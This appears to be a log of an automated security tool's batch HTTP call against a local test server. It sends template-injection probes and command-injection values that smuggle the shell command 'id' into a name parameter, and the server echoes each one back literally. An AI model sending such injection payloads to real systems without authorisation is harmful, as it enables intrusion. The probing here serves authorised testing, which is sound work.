# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Call ID**: 3EcEea6UDLETwqpSyk87hAeqnQZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32862
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /name/set?name=${7*7}
    /name/set?name=#{7*7}
    /name/set?name={{7*'7'}}
    /name/set?name=|id
    /name/set?name=%60id%60
    /name/set?name=$(id)
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [6/6] /name/set?name=$(id) -> Status: 200, Size: 22 bytes
[info] [4/6] /name/set?name=|id -> Status: 200, Size: 20 bytes
[info] [2/6] /name/set?name=#{7*7} -> Status: 400, Size: 22 bytes
[info] [1/6] /name/set?name=${7*7} -> Status: 200, Size: 23 bytes
[info] [3/6] /name/set?name={{7*'7'}} -> Status: 200, Size: 26 bytes
[info] [5/6] /name/set?name=%60id%60 -> Status: 200, Size: 21 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4139015690.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #6 ---
Path: /name/set?name=$(id)
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:52:34 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 22

Hostname set to: $(id)

--- Request #4 ---
Path: /name/set?name=|id
Status: 200
Size: 20 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:52:34 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 20

Hostname set to: |id

--- Request #2 ---
Path: /name/set?name=#{7*7}
Status: 400
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:52:34 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 22

Missing name parameter

--- Request #1 ---
Path: /name/set?name=${7*7}
Status: 200
Size: 23 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:52:34 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 23

Hostname set to: ${7*7}

--- Request #3 ---
Path: /name/set?name={{7*'7'}}
Status: 200
Size: 26 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:52:34 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 26

Hostname set to: {{7*'7'}}

--- Request #5 ---
Path: /name/set?name=%60id%60
Status: 200
Size: 21 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:52:34 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 21

Hostname set to: `id`


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 6      /name/set?name=$(id)                               200      22        
[info] 4      /name/set?name=|id                                 200      20        
[info] 2      /name/set?name=#{7*7}                              400      22        
[info] 1      /name/set?name=${7*7}                              200      23        
[info] 3      /name/set?name={{7*'7'}}                           200      26        
[info] 5      /name/set?name=%60id%60                            200      21        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
